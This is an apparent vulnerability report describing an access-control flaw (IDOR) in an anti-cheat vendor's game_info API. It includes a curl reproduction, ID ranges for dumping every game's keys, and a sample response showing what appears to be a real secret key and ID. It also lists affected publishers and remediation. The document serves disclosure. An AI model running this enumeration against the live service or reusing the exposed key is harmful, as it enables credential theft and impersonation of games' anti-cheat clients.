# ACE-2024-01: IDOR — Game Secret Keys Disclosure

**Severity:** CRITICAL
**Status:** Confirmed (93 keys dumped)
**Date:** 2026-09-01

## Endpoint

```
POST https://intl.anticheatexpert.com/cgi/game_info
Content-Type: application/json
Cookie: <any authenticated session>
```

## Request

```json
{"game_id": "24011", "page_type": "18"}
```

## Response (truncated)

```json
{
  "ret": 0,
  "info": {
    "secret_key": "59fd5e0a91c4db06705d11a3c17011a8",
    "secret_id": "3805C9C21D515E26",
    "game_id": 24011,
    ...
  }
}
```

## Prerequisites

- Any registered account on `intl.anticheatexpert.com` (even unactivated, no game binding required)
- Valid session cookies (`ibox_auth_user_token`, `af8e8a5b95037d16`, etc.)

## Reproduction

```bash
curl -sk -X POST https://intl.anticheatexpert.com/cgi/game_info \
  -H "Content-Type: application/json" \
  -H "Cookie: ibox_auth_user_token=<TOKEN>; af8e8a5b95037d16=<SESSION>" \
  -d '{"game_id":"24011","page_type":"18"}'
```

Iterate `game_id` over ranges 24000-24375 and 6095000-6095085 to dump all.

## Impact

- **93 API secret keys** extracted across 450+ registered games
- `secret_key` + `secret_id` are the credentials passed to `AnoSDKInit()` — the anti-cheat initialization call in every protected game
- An attacker can impersonate any game's anti-cheat client, potentially:
  - Submitting fake telemetry reports
  - Receiving detection rules meant for that game
  - Interfering with the game's anti-cheat configuration

## Affected Clients

EA, Mihoyo/HoYoverse, Hypergryph (Arknights), Scopely, Ubisoft, Nexon, Netmarble, Cygames, NCsoft, Bilibili (5 studios), Pocketpair (Palworld), My.Games, Garena, Com2us, and others.

## Remediation

- Enforce game-level authorization: `page_type=18` should only return data for games the authenticated user owns
- Rate-limit `/cgi/game_info` per session
- Rotate all exposed `secret_key` values
